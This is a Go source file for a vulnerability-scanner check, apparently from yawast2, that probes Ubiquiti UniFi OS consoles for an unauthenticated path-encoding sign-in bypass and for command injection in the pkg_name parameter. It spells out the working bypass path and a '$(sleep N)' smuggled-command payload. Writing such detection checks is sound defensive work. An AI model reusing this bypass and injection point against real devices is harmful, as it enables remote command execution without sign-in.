package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(UniFiOS{}) }

const (
	ruleUniFiAround = "app.unifi-os.cve-2026-34908"
	ruleUniFiExec   = "app.unifi-os.cve-2026-34910"
	unifiUpdate     = "/proxy/users/api/v2/ucs/update/latest_package"
	// unifiPublic is a path open to everyone, which the page above is
	// reached through: "../", encoded, three times.
	unifiPublic = "/api/auth/validate-sso/..%2f..%2f..%2f"
)

// UniFiOS checks Ubiquiti's UniFi OS (UniFi OS Server up to 5.0.6, and
// consoles before 5.1.10 to 5.1.12) for a chain that runs commands with no
// sign-in:
//
//   - CVE-2026-34908 and CVE-2026-34909: nginx asks another program whether
//     a request may pass, which reads the path as it was sent, and lets
//     anything under /api/auth/validate-sso/ through; nginx then follows
//     the path decoded. The probe asks for the package update page with no
//     package, which that page refuses in its own words, and nginx with a
//     401 when asked for plainly. (The two CVEs are the same flaw.)
//   - CVE-2026-34910: that page puts the package's name in a shell command.
//     The name is one nothing has, with a sleep in it, timed. The page
//     keeps its answers by name, so each request has a new one.
//
// A console that isn't set up yet has no sign-in to pass, and isn't
// reported. Validated on UniFi OS Server 5.0.6, with 5.0.8 fixed, in
// test/labs/unifi-os.
type UniFiOS struct{}

func (UniFiOS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.unifi-os",
		Name: "UniFi OS sign-in bypass and command injection (CVE-2026-34908, CVE-2026-34909, CVE-2026-34910)",
		Description: "On Ubiquiti's UniFi OS, asks for the package update page with no package through a path that needs no " +
			"sign-in, compared with asking plainly, and puts a sleep in the package's name, timed.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "ubiquiti", "unifi", "device", "auth-bypass", "cmdi", "rce"},
		Rules:         []string{ruleUniFiAround, ruleUniFiExec},
	}
}

func (UniFiOS) Run(ctx context.Context, env *engine.Env) error {
	unifi := false
	for _, ex := range pages(env) {
		unifi = unifi || bytes.Contains(ex.Body, []byte("<title>UniFi OS</title>")) || bytes.Contains(ex.Body, []byte("UNIFI_OS_MANIFEST"))
	}
	if !unifi {
		return nil
	}
	root := env.Target.Scheme + "://" + env.Target.Host
	bypass := root + unifiPublic + strings.TrimPrefix(unifiUpdate, "/")
	const refused = "query param pkg_name required"
	ex, err := env.HTTP.Get(ctx, bypass)
	if err != nil || !bytes.Contains(ex.Body, []byte(refused)) {
		return err
	}
	plain, err := env.HTTP.Get(ctx, root+unifiUpdate)
	if err != nil || plain.Response.StatusCode != http.StatusUnauthorized {
		return err
	}
	ev := ex.Evidence()
	ev.Highlight = refused
	ev.Data = map[string]string{"shown": "the package update page answered that it needs a package's name, through a path open to everyone; " +
		"asked for plainly, it's refused (401)"}
	env.Emit(finding.Finding{RuleID: ruleUniFiAround, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: bypass, Method: http.MethodGet}, Evidence: ev})

	name := func(secs int) string {
		return "yw" + strings.ToLower(inject.Letters(8)) + "$(sleep " + strconv.Itoa(secs) + ")"
	}
	res, slept := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		return http.NewRequestWithContext(ctx, http.MethodGet, bypass+"?pkg_name="+url.QueryEscape(name(secs)), nil)
	})
	if slept != nil {
		emitSlept(env, ruleUniFiExec, "the package's name", unifiPayload(slept), finding.Location{URL: bypass, Method: http.MethodGet,
			Parameter: "pkg_name", ParameterIn: "query"}, res, slept, nil)
	}
	return nil
}

// unifiPayload is the package's name a request was sent with.
func unifiPayload(ex *httpx.Exchange) string { return ex.Request.URL.Query().Get("pkg_name") }
